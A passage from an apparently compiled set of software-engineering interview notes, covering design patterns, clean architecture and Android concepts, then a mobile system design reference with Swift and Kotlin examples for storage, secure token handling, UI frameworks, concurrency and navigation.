      Observer
        Event subscription
      Strategy
        Interchangeable algorithms
      Command
        Encapsulate requests
```

### Common Anti-Patterns

| Anti-Pattern | Problem | Solution |
|---|---|---|
| **God Object** | One class does everything | Single Responsibility Principle |
| **Spaghetti Code** | Tangled, unstructured code | Modular architecture |
| **Prop Drilling** | Passing props through many layers | Context / state management |
| **N+1 Query** | 1 query + N more for related data | JOINs, DataLoader, batching |
| **Magic Numbers** | Unnamed constants in code | Named constants / enums |

---

## 34. Clean Architecture

```mermaid
graph TD
    subgraph Layers["Clean Architecture Layers (inside → out)"]
        E2["🔴 Entities\nCore business rules\nNo dependencies"]
        UC2["🟡 Use Cases\nApplication business logic\nDepends on Entities"]
        A2["🔵 Interface Adapters\nControllers, Presenters, Gateways\nDepends on Use Cases"]
        F2["⚫ Frameworks & Drivers\nUI, DB, Web, External APIs\nDepends on Adapters"]
    end
    F2 --> A2 --> UC2 --> E2
```

**The Dependency Rule:** Source code dependencies only point **inward**. Nothing in an inner circle knows anything about the outer circles.

**Benefits:** Testable (entities require no framework), flexible (swap UI or DB without changing business logic), maintainable.

---

## 35. Composable Architecture (TCA)

**The Composable Architecture (TCA)** is a library for building applications in Swift in a consistent, understandable, and testable way. Created by Point-Free.

```mermaid
graph LR
    View3["SwiftUI View"] -->|"send action"| Store["Store\n(State + Reducer)"]
    Store -->|"new state"| View3
    Store --> Reducer["Reducer\n(State, Action) → State + Effect"]
    Reducer -->|"side effect"| Effect["Effect\n(async work, API calls)"]
    Effect -->|"action"| Store

    style Store fill:#f97316,color:#fff
    style Reducer fill:#7c3aed,color:#fff
```

**Core concepts:** `State`, `Action`, `Reducer`, `Store`, `Effect`.
**Benefits:** Unidirectional data flow, easy unit testing, composable feature modules.

---

## 36. Android Concepts

### ViewModel vs LiveData

| Feature | ViewModel | LiveData |
|---|---|---|
| **Purpose** | Store & manage UI-related data | Observable data holder |
| **Lifecycle aware** | Survives configuration changes | Observes lifecycle, auto-unsubscribes |
| **Modern alternative** | Still used | **StateFlow / SharedFlow** (Kotlin) |

### Fragment vs Activity

```mermaid
graph TD
    Activity2["Activity\n(Full screen, independent lifecycle)"] --> FragA["Fragment A\n(Left panel)"]
    Activity2 --> FragB["Fragment B\n(Right panel)"]
    FragA -.->|"Reuse in"| Activity3["Another Activity"]
```

### Service vs BroadcastReceiver

| Component | Purpose | Runs in |
|---|---|---|
| **Service** | Long-running background task | Main thread (manage threading yourself) |
| **IntentService** *(deprecated)* | Sequential background tasks | Worker thread (auto) |
| **BroadcastReceiver** | System/app-wide event listener | Main thread, short-lived |

### Looper, Handler, MessageQueue

```mermaid
graph LR
    Thread["Worker Thread"] -->|"post message"| MQ["MessageQueue"]
    MQ --> Looper2["Looper\n(infinite loop)"]
    Looper2 --> Handler["Handler\n(dispatches messages)"]
    Handler --> MainThread["Main Thread\n(UI updates)"]
```

### Memory Leaks in Android
- **Common causes:** Static references to Context, unregistered listeners, inner class holding outer reference.
- **Prevention:** Use `WeakReference`, unregister in `onDestroy`, use `lifecycleScope` for coroutines.
- **Tools:** LeakCanary, Android Profiler.

### AIDL (Android Interface Definition Language)
Enables **Inter-Process Communication (IPC)** between apps in separate processes. Define interface in `.aidl` file; build tools generate Java/Kotlin stubs.

### SQLite in Android
Embedded relational database. Access via `SQLiteOpenHelper` or **Room** (recommended ORM that provides compile-time SQL verification).

### Parcelable vs Serializable

| | Serializable | Parcelable |
|---|---|---|
| **Language** | Java | Android-specific |
| **Performance** | Slow (reflection) | Fast (manual, no reflection) |
| **Implementation** | Easy (just implement interface) | Verbose (manual implementation) |
| **Modern** | Avoid | ✅ Use (or `@Parcelize` annotation) |

---

## 37. Eventual Consistency & Event Sourcing

### Eventual Consistency
In a distributed system, after a write, all replicas will **eventually** converge to the same value — but not immediately.

```mermaid
sequenceDiagram
    participant Client4
    participant Primary2 as Primary DB
    participant Replica1 as Replica 1
    participant Replica2 as Replica 2

    Client4->>Primary2: Write: user.name = "Alice"
    Primary2-->>Client4: ACK (success)
    Note over Replica1,Replica2: Replication lag (50ms)
    Client4->>Replica1: Read: user.name
    Replica1-->>Client4: "Bob" (stale data!)
    Primary2->>Replica1: Replicate
    Primary2->>Replica2: Replicate
    Note over Replica1,Replica2: Now consistent: "Alice"
```

### Event Sourcing
Instead of storing current state, store a **sequence of events** that led to the current state.

```mermaid
graph LR
    E1["OrderCreated"] --> E2["ItemAdded"]
    E2 --> E3["PaymentApplied"]
    E3 --> E4["OrderShipped"]
    E4 --> CurrentState["Current State:\nOrder #123 - Shipped"]

    style CurrentState fill:#059669,color:#fff
```

**Benefits:** Full audit trail, replay to any point in time, temporal queries.
**Use cases:** Banking, e-commerce orders, CQRS systems.

---

## 38. Tree Shaking & Lightweight Injection Token

### Tree Shaking
**Dead code elimination** at build time. Bundlers (Webpack, Vite, Rollup) analyze imports and only include code actually used.

```
// Only debounce and throttle used:
import { debounce, throttle } from 'lodash-es'

// Tree shaker removes all other lodash functions from bundle ✅
```

### Lightweight Injection Token (Angular)
An `InjectionToken` that doesn't carry its type at runtime, keeping bundle size small. Used for optional or interface-typed dependencies.

```typescript
export const MY_CONFIG = new InjectionToken<AppConfig>('my-config');
```

---

## 39. Elasticsearch & ELK Stack

*(See [Section 4](#4-aws-elasticsearch--elk-stack) for the full ELK Stack diagram)*

### Elasticsearch Core Concepts

| Concept | Description |
|---|---|
| **Index** | Like a database table; stores documents |
| **Document** | A JSON object stored in an index |
| **Inverted Index** | Maps terms → documents (enables fast full-text search) |
| **Shard** | A horizontal partition of an index (enables distribution) |
| **Replica** | A copy of a shard (for availability and read scaling) |
| **Mapping** | Schema definition for an index |
| **Query DSL** | JSON-based query language |

### ViewModel vs LiveData in Android (Modern Approach)

```mermaid
graph LR
    VM["ViewModel\n(StateFlow<UiState>)"] -->|"collects in"| View4["Composable / Fragment"]
    View4 -->|"events"| VM
    VM --> Repo["Repository"]
    Repo --> Network["Network / DB"]

    style VM fill:#4285F4,color:#fff
```

---

## 40. ANR vs. Crash (Android)

```mermaid
graph TD
    Problem["App Failure"] --> Crash2["💥 Crash\nUnhandled exception\n(NullPointerException)\nApp closes immediately\nStack trace generated"]
    Problem --> ANR2["🥶 ANR\nUI thread blocked > 5s\nApp freezes\nUser sees 'Wait / Force Close' dialog\nThread dump generated"]

    Crash2 --> Fix1["Fix: Handle exceptions\nTry-catch, null checks"]
    ANR2 --> Fix2["Fix: Move work off main thread\nasync/await, coroutines\nRoom async queries"]

    style Crash2 fill:#dc2626,color:#fff
    style ANR2 fill:#f59e0b,color:#000
    style Fix1 fill:#059669,color:#fff
    style Fix2 fill:#059669,color:#fff
```

### ANR vs Crash Comparison

| Feature | Crash | ANR |
|---|---|---|
| **Cause** | Unhandled exception | UI thread blocked > 5 seconds |
| **User experience** | App closes abruptly | App freezes, dialog shown |
| **Debug artifact** | Stack trace | Thread dump |
| **Ease of debugging** | Easier (clear stack trace) | Harder (state snapshot) |
| **Prevention** | Null checks, try-catch | Move work to background thread |

> **ANR Example:** Performing a database query directly on the main thread causes the UI to freeze for the duration of the query. **Fix:** Use Kotlin coroutines (`viewModelScope.launch { withContext(Dispatchers.IO) { ... } }`) to move the query to a background thread.

---

*Last updated: June 2026 | Clean version of Description-UI Questions*


---

<a id="document-014"></a>
## Source: `Description-Mobile-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Mobile System Design — Complete Reference (Swift / Kotlin)

---

## Table of Contents

1. [Data Storage](#1-data-storage)
2. [UI Frameworks](#2-ui-frameworks)
3. [Observability & Testing](#3-observability--testing)
4. [Privacy & Security](#4-privacy--security)
5. [Cross-Cutting Themes](#5-cross-cutting-themes)

---

## 1. Data Storage

### Overview
Choosing the right storage mechanism directly impacts performance, security, and maintainability. The decision flows from data size and sensitivity: tiny settings → key-value; structured relational data → embedded DB; sensitive credentials → OS-protected secure storage; blobs/media → file system; typed complex objects → binary/proto store.

### Storage Selection Architecture

```mermaid
flowchart TD
    Start(["Data to Store"]) --> Q1{"Sensitive?<br>Credentials / Tokens"}
    Q1 -->|Yes| SEC["Secure Storage<br>Keychain / EncryptedSharedPreferences"]
    Q1 -->|No| Q2{"Data Type?"}
    Q2 -->|"Simple key-value<br>Settings / Flags"| KV["Key-Value Store<br>UserDefaults / DataStore"]
    Q2 -->|"Structured Relational"| DB["Database<br>Core Data / Room"]
    Q2 -->|"Large files<br>Media / Docs"| FS["File Storage<br>Documents / Internal Storage"]
    Q2 -->|"Complex typed objects"| BIN["Binary Storage<br>Proto DataStore"]

    classDef secure fill:#ef4444,color:#fff
    classDef kv fill:#22c55e,color:#fff
    classDef db fill:#1e40af,color:#fff
    classDef fs fill:#8b5cf6,color:#fff
    classDef bin fill:#f59e0b,color:#fff
    class SEC secure
    class KV kv
    class DB db
    class FS fs
    class BIN bin
```

---

### 1.1 Key-Value Storage

**Overview:** Lightweight persistence for user preferences, settings flags, and small primitives. Not suited for complex objects or queries. iOS uses `UserDefaults`; Android's modern equivalent is `Preferences DataStore` — async, coroutine-based, and crash-safe.

```swift
// iOS — UserDefaults
class SettingsStore {
    private let defaults = UserDefaults.standard

    var isDarkModeEnabled: Bool {
        get { defaults.bool(forKey: "darkMode") }
        set { defaults.set(newValue, forKey: "darkMode") }
    }

    func reset() { defaults.removeObject(forKey: "darkMode") }
}
```

```kotlin
// Android — Preferences DataStore (Jetpack)
val Context.dataStore: DataStore<Preferences> by preferencesDataStore(name = "settings")

class SettingsRepository(private val dataStore: DataStore<Preferences>) {
    private val DARK_MODE = booleanPreferencesKey("darkMode")

    val isDarkModeEnabled: Flow<Boolean> = dataStore.data
        .map { prefs -> prefs[DARK_MODE] ?: false }

    suspend fun setDarkMode(enabled: Boolean) {
        dataStore.edit { prefs -> prefs[DARK_MODE] = enabled }
    }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| Why prefer DataStore over SharedPreferences on Android? | SharedPreferences is synchronous and can cause ANRs on the main thread; DataStore is fully async via Kotlin Flow and handles exceptions without crashing |
| Can UserDefaults store complex objects? | Only NSData, NSString, NSNumber, NSDate, NSArray, NSDictionary natively; for custom types use `Codable` + `Data` serialization |
| What happens to UserDefaults on app delete? | iOS clears it; but iCloud-synced keys persist in iCloud — always explicit-clear sensitive data before logout |

---

### 1.2 Database Storage

**Overview:** Use an embedded database for structured data requiring queries, sorting, and relational integrity. Room (Android) and Core Data (iOS) are the platform ORMs; both sit on top of SQLite.

```mermaid
flowchart LR
    App["App Layer"] --> ORM["ORM Layer<br>Room / Core Data"]
    ORM --> SQLite[("SQLite Engine")]
    ORM --> Cache["In-Memory Cache<br>DAO / NSFetchedResultsController"]

    classDef app fill:#0f172a,color:#fff
    classDef orm fill:#8b5cf6,color:#fff
    classDef db fill:#1e40af,color:#fff
    class App app
    class ORM orm
    class SQLite,Cache db
```

```swift
// iOS — Core Data stack
import CoreData

class PersistenceController {
    static let shared = PersistenceController()
    let container: NSPersistentContainer

    init() {
        container = NSPersistentContainer(name: "Model")
        container.loadPersistentStores { _, error in
            if let error { fatalError("CoreData load failed: \(error)") }
        }
        container.viewContext.automaticallyMergesChangesFromParent = true
    }

    func save() throws {
        let ctx = container.viewContext
        guard ctx.hasChanges else { return }
        try ctx.save()
    }
}
```

```kotlin
// Android — Room Database
@Entity(tableName = "users")
data class UserEntity(
    @PrimaryKey val id: String,
    val name: String,
    val email: String
)

@Dao
interface UserDao {
    @Query("SELECT * FROM users WHERE id = :id")
    suspend fun findById(id: String): UserEntity?

    @Insert(onConflict = OnConflictStrategy.REPLACE)
    suspend fun upsert(user: UserEntity)
}

@Database(entities = [UserEntity::class], version = 1)
abstract class AppDatabase : RoomDatabase() {
    abstract fun userDao(): UserDao

    companion object {
        fun build(context: Context) = Room
            .databaseBuilder(context, AppDatabase::class.java, "app-db")
            .build()
    }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| When would you choose Room over raw SQLite? | Room provides compile-time SQL verification, typed DAOs, Flow/LiveData integration, and migration helpers — eliminating boilerplate and catching errors at build time |
| What is Core Data's biggest thread-safety risk? | NSManagedObjectContext is not thread-safe; always use `perform` / `performAndWait` or a dedicated background context for off-main-thread work |
| How do you handle schema migrations in Room? | Provide `Migration(from, to)` objects with SQL; Room validates the schema hash on open and applies migrations in order; use `fallbackToDestructiveMigration()` only in dev |
| Realm vs Room — when to prefer Realm? | Realm excels at object-graph traversals and cross-platform shared logic (KMM); Room has better Jetpack ecosystem integration and compile-time SQL safety |
| How do you test DAOs? | Use `Room.inMemoryDatabaseBuilder()` in instrumented tests — fast, no disk I/O, auto-cleaned after each test run |

---

### 1.3 Secure Storage

**Overview:** Auth tokens, passwords, and cryptographic keys must live in OS-managed encrypted containers — never in plain `UserDefaults` or `SharedPreferences`.

```swift
// iOS — Keychain wrapper
import Security

struct KeychainHelper {
    static func save(_ data: Data, service: String, account: String) throws {
        let query: [String: Any] = [
            kSecClass as String:       kSecClassGenericPassword,
            kSecAttrService as String: service,
            kSecAttrAccount as String: account,
            kSecValueData as String:   data
        ]
        SecItemDelete(query as CFDictionary)
        let status = SecItemAdd(query as CFDictionary, nil)
        guard status == errSecSuccess else { throw KeychainError.saveFailed(status) }
    }

    static func load(service: String, account: String) throws -> Data {
        let query: [String: Any] = [
            kSecClass as String:       kSecClassGenericPassword,
            kSecAttrService as String: service,
            kSecAttrAccount as String: account,
            kSecReturnData as String:  true
        ]
        var result: AnyObject?
        let status = SecItemCopyMatching(query as CFDictionary, &result)
        guard status == errSecSuccess, let data = result as? Data else {
            throw KeychainError.notFound
        }
        return data
    }
}

enum KeychainError: Error { case saveFailed(OSStatus), notFound }
```

```kotlin
// Android — EncryptedSharedPreferences
import androidx.security.crypto.EncryptedSharedPreferences
import androidx.security.crypto.MasterKey

class SecurePreferences(context: Context) {
    private val masterKey = MasterKey.Builder(context)
        .setKeyScheme(MasterKey.KeyScheme.AES256_GCM)
        .build()

    private val prefs = EncryptedSharedPreferences.create(
        context, "secure_prefs", masterKey,
        EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
        EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM
    )

    fun saveToken(token: String) = prefs.edit().putString("auth_token", token).apply()
    fun getToken(): String? = prefs.getString("auth_token", null)
    fun clearToken() = prefs.edit().remove("auth_token").apply()
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| Why not store tokens in UserDefaults / SharedPreferences? | Both are plain-text files readable from device backups or with physical access; Keychain / EncryptedSharedPreferences use hardware-backed encryption |
| What is the Android Keystore system? | Hardware-backed key store (TEE / StrongBox) that keeps key material inside a secure enclave — key extraction is impossible even with root |
| How does iOS Keychain accessibility affect UX? | `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` is most secure (no iCloud sync, device-only), but breaks cross-device scenarios; balance with sensitivity |
| Does Keychain data survive app reinstall on iOS? | Yes by default — Keychain items persist unless explicitly deleted. Android `EncryptedSharedPreferences` does NOT survive reinstall (key is app-bound) |

---

### 1.4 File Storage

**Overview:** Large unstructured data (images, audio, documents) belongs on the file system. iOS and Android each provide organized directory hierarchies with different backup and eviction behaviors.

```mermaid
flowchart TD
    subgraph iOS_Storage ["iOS File System"]
        Docs["Documents/<br>User files — iCloud backed"]
        Lib["Library/<br>App support + Caches<br>OS may evict Caches/"]
        Tmp["tmp/<br>Temporary — OS may delete"]
    end
    subgraph Android_Storage ["Android File System"]
        Int["Internal Storage<br>App-private, no permissions"]
        Ext["External / Shared Storage<br>Requires READ_EXTERNAL_STORAGE"]
    end

    classDef ios fill:#0f172a,color:#fff
    classDef android fill:#22c55e,color:#fff
    class Docs,Lib,Tmp ios
    class Int,Ext android
```

```swift
// iOS — Documents directory read/write
func saveDocument(data: Data, filename: String) throws -> URL {
    let docURL = FileManager.default
        .urls(for: .documentDirectory, in: .userDomainMask).first!
    let fileURL = docURL.appendingPathComponent(filename)
    try data.write(to: fileURL, options: .atomic)
    return fileURL
}

func readDocument(filename: String) throws -> Data {
    let docURL = FileManager.default
        .urls(for: .documentDirectory, in: .userDomainMask).first!
    return try Data(contentsOf: docURL.appendingPathComponent(filename))
}
```

```kotlin
// Android — internal file storage
class FileRepository(private val context: Context) {
    fun saveFile(filename: String, content: ByteArray) {
        context.openFileOutput(filename, Context.MODE_PRIVATE).use { it.write(content) }
    }

    fun readFile(filename: String): ByteArray =
        context.openFileInput(filename).use { it.readBytes() }

    fun deleteFile(filename: String): Boolean = context.deleteFile(filename)
}
```

---

### 1.5 Binary Storage — Proto DataStore (Android)

**Overview:** Proto DataStore stores structured, type-safe objects as Protocol Buffers — eliminating string-key typos, providing schema evolution, and offering better type safety than Preferences DataStore.

```kotlin
// Proto DataStore setup
// 1. Define .proto schema (user_prefs.proto)
// syntax = "proto3";
// message UserPrefs { bool dark_mode = 1; string locale = 2; }

object UserPrefsSerializer : Serializer<UserPrefs> {
    override val defaultValue: UserPrefs = UserPrefs.getDefaultInstance()
    override suspend fun readFrom(input: InputStream): UserPrefs = UserPrefs.parseFrom(input)
    override suspend fun writeTo(t: UserPrefs, output: OutputStream) = t.writeTo(output)
}

val Context.userPrefsStore by dataStore("user_prefs.pb", UserPrefsSerializer)

class UserPrefsRepository(private val dataStore: DataStore<UserPrefs>) {
    val prefs: Flow<UserPrefs> = dataStore.data

    suspend fun setDarkMode(enabled: Boolean) {
        dataStore.updateData { current -> current.toBuilder().setDarkMode(enabled).build() }
    }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| Proto DataStore vs Preferences DataStore? | Proto DataStore uses a Protobuf schema for strong typing and schema evolution; Preferences DataStore uses string keys with no compile-time safety |
| How does Proto DataStore handle schema migration? | Add new fields with new field numbers; old data deserializes with default values for new fields — backward-compatible by design |
| What is ObjectBox and when to prefer it? | ObjectBox is a NoSQL object-persistence engine with very fast object graph traversal; prefer over Room when you have deeply nested object graphs or need cross-platform Kotlin support |

---

### 1.6 Performance & Optimization

**Overview:** App performance spans memory management, CPU/battery efficiency, rendering smoothness, startup speed, and download footprint. Each axis has distinct tooling and trade-offs.

```mermaid
flowchart TD
    Perf(["Performance Axes"]) --> Mem["a. Memory<br>Leak detection<br>Xcode Instruments / Android Profiler"]
    Perf --> CPU["b. CPU and Battery<br>Background task scheduling<br>WorkManager / BackgroundTasks"]
    Perf --> Render["c. Rendering<br>60fps target<br>Avoid main-thread work"]
    Perf --> Start["d. App Startup<br>Deferred init<br>Lazy loading"]
    Perf --> Size["e. App Size<br>Asset compression<br>App Bundles / On-demand resources"]

    classDef perf fill:#8b5cf6,color:#fff
    classDef axis fill:#1e40af,color:#fff
    class Perf perf
    class Mem,CPU,Render,Start,Size axis
```

```swift
// iOS — Background task scheduling (BackgroundTasks framework)
import BackgroundTasks

func registerBackgroundTask() {
    BGTaskScheduler.shared.register(
        forTaskWithIdentifier: "com.app.refresh", using: nil
    ) { task in handleRefresh(task: task as! BGAppRefreshTask) }
}

func scheduleRefresh() {
    let request = BGAppRefreshTaskRequest(identifier: "com.app.refresh")
    request.earliestBeginDate = Date(timeIntervalSinceNow: 15 * 60)
    try? BGTaskScheduler.shared.submit(request)
}

private func handleRefresh(task: BGAppRefreshTask) {
    scheduleRefresh() // reschedule
    task.expirationHandler = { task.setTaskCompleted(success: false) }
    // perform sync work...
    task.setTaskCompleted(success: true)
}
```

```kotlin
// Android — WorkManager for deferred background work
class SyncWorker(context: Context, params: WorkerParameters) : CoroutineWorker(context, params) {
    override suspend fun doWork(): Result = try {
        // perform sync
        Result.success()
    } catch (e: Exception) {
        if (runAttemptCount < 3) Result.retry() else Result.failure()
    }
}

fun schedulePeriodic(context: Context) {
    val request = PeriodicWorkRequestBuilder<SyncWorker>(15, TimeUnit.MINUTES)
        .setConstraints(
            Constraints.Builder().setRequiredNetworkType(NetworkType.CONNECTED).build()
        ).build()
    WorkManager.getInstance(context).enqueueUniquePeriodicWork(
        "sync", ExistingPeriodicWorkPolicy.KEEP, request
    )
}
```

**Interview Talking Points — Performance:**

| Question | Answer |
|---|---|
| What causes memory leaks in iOS Swift? | Strong reference cycles: delegates / closures capturing `self` strongly. Fix with `[weak self]` or `[unowned self]` in closures |
| What causes memory leaks in Android? | Holding an `Activity` or `Context` reference in a static field or long-lived singleton; use `WeakReference<Activity>` or `applicationContext` instead |
| How does Doze Mode affect your app? | Doze defers alarms, network, and jobs. Use `WorkManager` with constraints — not exact `AlarmManager` timers — for deferred background work |
| What is jank and how do you fix it? | Jank = dropped frames below 60 fps caused by main-thread work. Move heavy operations to background threads / coroutines; use `RecyclerView` recycling; eliminate overdraw |
| How do App Bundles reduce download size? | Play generates split APKs per ABI, screen density, and language — users download only slices matching their device |

---

## 2. UI Frameworks

### Overview
Mobile UI frameworks split into **declarative** (describe desired state, framework diffs and updates) and **imperative** (explicitly mutate the view hierarchy). Both platforms have shifted to declarative as the modern default — SwiftUI and Jetpack Compose — while UIKit and the XML View System remain production-scale.

### Framework Taxonomy

```mermaid
flowchart LR
    subgraph iOS_UI ["iOS"]
        SwiftUI["SwiftUI<br>Declarative<br>State-driven"]
        UIKit["UIKit<br>Imperative<br>ViewController-based"]
    end
    subgraph Android_UI ["Android"]
        Compose["Jetpack Compose<br>Declarative<br>Composable functions"]
        ViewSys["View System XML<br>Imperative<br>Activity / Fragment"]
    end
    SwiftUI <-->|"Interop<br>UIViewRepresentable"| UIKit
    Compose <-->|"Interop<br>AndroidView"| ViewSys

    classDef decl fill:#22c55e,color:#fff
    classDef imp fill:#8b5cf6,color:#fff
    class SwiftUI,Compose decl
    class UIKit,ViewSys imp
```

---

### 2.1 Declarative UI

```swift
// iOS — SwiftUI reactive counter
struct CounterView: View {
    @State private var count = 0

    var body: some View {
        VStack(spacing: 16) {
            Text("Count: \(count)").font(.largeTitle)
            Button("Increment") { count += 1 }.buttonStyle(.borderedProminent)
        }
    }
}
```

```kotlin
// Android — Jetpack Compose reactive counter
@Composable
fun CounterScreen(vm: CounterViewModel = viewModel()) {
    val count by vm.count.collectAsState()
    Column(
        horizontalAlignment = Alignment.CenterHorizontally,
        verticalArrangement = Arrangement.spacedBy(16.dp)
    ) {
        Text("Count: $count", style = MaterialTheme.typography.headlineLarge)
        Button(onClick = vm::increment) { Text("Increment") }
    }
}

class CounterViewModel : ViewModel() {
    private val _count = MutableStateFlow(0)
    val count: StateFlow<Int> = _count.asStateFlow()
    fun increment() { _count.update { it + 1 } }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| What is recomposition in Jetpack Compose? | When state changes, Compose re-executes only the composable functions that read that state — not the entire tree |
| How does SwiftUI know when to re-render? | It observes `@State`, `@ObservedObject`, and `@EnvironmentObject` properties; when they change, only the affected `View.body` is recomputed |
| When should you still use UIKit over SwiftUI? | Complex custom gesture recognizers, performance-critical lists with heterogeneous cells, or targeting iOS < 14 |

---

### 2.2 Lifecycle Management

```mermaid
stateDiagram-v2
    [*] --> NotRunning
    NotRunning --> Foreground : Launch
    Foreground --> Background : Home / Switch app
    Background --> Foreground : Resume
    Background --> Suspended : OS pauses
    Suspended --> NotRunning : OS kills
    Foreground --> NotRunning : Terminate
```

```swift
// iOS — SwiftUI scene phase lifecycle
struct MyApp: App {
    @Environment(\.scenePhase) private var scenePhase

    var body: some Scene {
        WindowGroup { ContentView() }
            .onChange(of: scenePhase) { phase in
                switch phase {
                case .active:     print("active")
                case .inactive:   print("inactive")
                case .background: print("background — save state")
                @unknown default: break
                }
            }
    }
}
```

```kotlin
// Android — ProcessLifecycleOwner observer
class AppLifecycleObserver : DefaultLifecycleObserver {
    override fun onStart(owner: LifecycleOwner) = println("foregrounded")
    override fun onStop(owner: LifecycleOwner)  = println("backgrounded — save state")
}

// In Application.onCreate()
ProcessLifecycleOwner.get().lifecycle.addObserver(AppLifecycleObserver())
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| What is `onSaveInstanceState` for? | Persists transient UI state (scroll position, text input) across process death or configuration changes; not for large objects — use ViewModel for those |
| What is the difference between onStop and onDestroy in Android? | `onStop` = app backgrounded but alive; `onDestroy` = activity finishing (back press) or system recreation (rotation) |
| How does SceneDelegate differ from AppDelegate in iOS? | AppDelegate handles app-level events; SceneDelegate handles scene (window) lifecycle — enabling multiple-window support on iPad |

---

### 2.3 Threading & Concurrency

```mermaid
flowchart TD
    UI["Main Thread<br>UI Updates Only"] -->|"async/await<br>Coroutines"| BG["Background Thread<br>Network · DB · CPU"]
    BG -->|"DispatchQueue.main<br>withContext(Dispatchers.Main)"| UI

    subgraph iOS_Conc ["iOS Concurrency"]
        GCD["GCD DispatchQueue<br>Low-level C API"]
        Async["Swift async/await<br>Structured concurrency"]
        Actor["Actors<br>Thread-safe mutable state"]
    end
    subgraph And_Conc ["Android Concurrency"]
        Coro["Kotlin Coroutines<br>viewModelScope / lifecycleScope"]
        FlowS["Flow / StateFlow<br>Reactive streams"]
    end

    classDef main fill:#ef4444,color:#fff
    classDef bg fill:#22c55e,color:#fff
    class UI main
    class BG bg
```

```swift
// iOS — Swift Actor for thread-safe cache
actor UserCache {
    private var cache: [String: User] = [:]
    func get(id: String) -> User? { cache[id] }
    func set(id: String, user: User) { cache[id] = user }
}

// Fetching with async/await
func fetchUser(id: String) async throws -> User {
    let url = URL(string: "https://api.example.com/users/\(id)")!
    let (data, _) = try await URLSession.shared.data(from: url)
    return try JSONDecoder().decode(User.self, from: data)
}
```

```kotlin
// Android — Coroutines with StateFlow
class UserViewModel(private val repo: UserRepository) : ViewModel() {
    val user: StateFlow<User?> = repo.userFlow
        .stateIn(viewModelScope, SharingStarted.WhileSubscribed(5000), null)

    fun loadUser(id: String) {
        viewModelScope.launch {
            runCatching { withContext(Dispatchers.IO) { repo.fetchUser(id) } }
                .onFailure { /* handle error */ }
        }
    }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| What is a Swift Actor? | A reference type with compiler-enforced mutual exclusion; mutable state can only be accessed from within the actor's executor, eliminating data races at compile time |
| What is `viewModelScope`? | A `CoroutineScope` tied to the ViewModel lifecycle that auto-cancels all coroutines when the ViewModel is cleared — preventing memory leaks |
| GCD vs Swift async/await? | GCD is callback-based and error-prone for complex flows; async/await provides structured concurrency with propagated cancellation and linear, readable code |
| How does `Dispatchers.IO` differ from `Dispatchers.Default`? | IO is for blocking I/O (up to 64 threads); Default is for CPU-bound work (threads = CPU cores). Never block on `Dispatchers.Main` |

---

### 2.4 Navigation

```swift
// iOS — SwiftUI NavigationStack with type-safe routing
struct RootView: View {
    var body: some View {
        NavigationStack {
            HomeView()
                .navigationTitle("Home")
                .navigationDestination(for: User.self) { UserDetailView(user: $0) }
        }
    }
}

// Coordinator pattern for UIKit
protocol Coordinator: AnyObject {
    var navigationController: UINavigationController { get }
    func start()
}

class AppCoordinator: Coordinator {
    let navigationController: UINavigationController
    init(nav: UINavigationController) { navigationController = nav }

    func start() {
        let vc = HomeViewController()
        vc.coordinator = self
        navigationController.pushViewController(vc, animated: false)
    }
}
```

```kotlin
// Android — Navigation Component in Compose
@Composable
fun AppNavigation() {
    val navController = rememberNavController()
    NavHost(navController, startDestination = "home") {
        composable("home") {
            HomeScreen(onUserClick = { id -> navController.navigate("user/$id") })
        }
        composable(
            "user/{id}",
            arguments = listOf(navArgument("id") { type = NavType.StringType })
        ) { entry ->
            UserDetailScreen(userId = entry.arguments?.getString("id")!!)
        }
    }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| What is the Coordinator pattern? | Decouples navigation logic from view controllers; VCs delegate routing decisions to a Coordinator, making them independently testable |
| What is a deep link? | A URL that navigates directly to specific in-app content. iOS handles via `onOpenURL`; Android via `<intent-filter>` with `ACTION_VIEW` |
| How does Navigation Component handle back stack on Android? | It manages a `NavBackStack` automatically; `popUpTo` with `inclusive = true` clears destinations to prevent stacking on re-navigation |

---

### 2.5 Data Binding

```swift
// iOS — Combine + ObservableObject
class LoginViewModel: ObservableObject {
    @Published var email = ""
    @Published var password = ""

    var isLoginEnabled: AnyPublisher<Bool, Never> {
        Publishers.CombineLatest($email, $password)
            .map { !$0.isEmpty && $1.count >= 6 }
            .eraseToAnyPublisher()
    }
}

struct LoginView: View {
    @StateObject private var vm = LoginViewModel()
    @State private var canLogin = false

    var body: some View {
        Form {
            TextField("Email", text: $vm.email)
            SecureField("Password", text: $vm.password)
            Button("Login") { /* login */ }.disabled(!canLogin)
        }
        .onReceive(vm.isLoginEnabled) { canLogin = $0 }
    }
}
```

```kotlin
// Android — Compose state + derivedStateOf
class LoginViewModel : ViewModel() {
    var email    by mutableStateOf("")
    var password by mutableStateOf("")
    val isLoginEnabled by derivedStateOf { email.isNotBlank() && password.length >= 6 }
}

@Composable
fun LoginScreen(vm: LoginViewModel = viewModel()) {
    Column {
        TextField(value = vm.email,    onValueChange = { vm.email = it },    label = { Text("Email") })
        TextField(value = vm.password, onValueChange = { vm.password = it }, label = { Text("Password") })
        Button(onClick = { /* login */ }, enabled = vm.isLoginEnabled) { Text("Login") }
    }
}
```

**Interview Talking Points:**

| Question | Answer |
|---|---|
| LiveData vs StateFlow? | StateFlow has no Activity/Fragment dependency, works in any coroutine scope, and has `value` as a non-null property. LiveData is lifecycle-aware but tightly coupled to Android architecture |
| What is KVO? | Key-Value Observing — Objective-C runtime mechanism to observe property changes via `addObserver`; replaced by Combine / `@Published` in modern Swift |
| What does `derivedStateOf` do in Compose? | Creates a state that only triggers recomposition when its computed value changes, not every time its inputs change — important for expensive derivations |

---

### 2.6 Runtime

**Overview:** iOS compiles Swift to native ARM64 machine code via LLVM, giving deterministic performance. Android compiles to DEX bytecode; ART applies AOT + JIT compilation at runtime with profile-guided optimization.

```mermaid
flowchart LR
    subgraph iOS_RT ["iOS Runtime"]
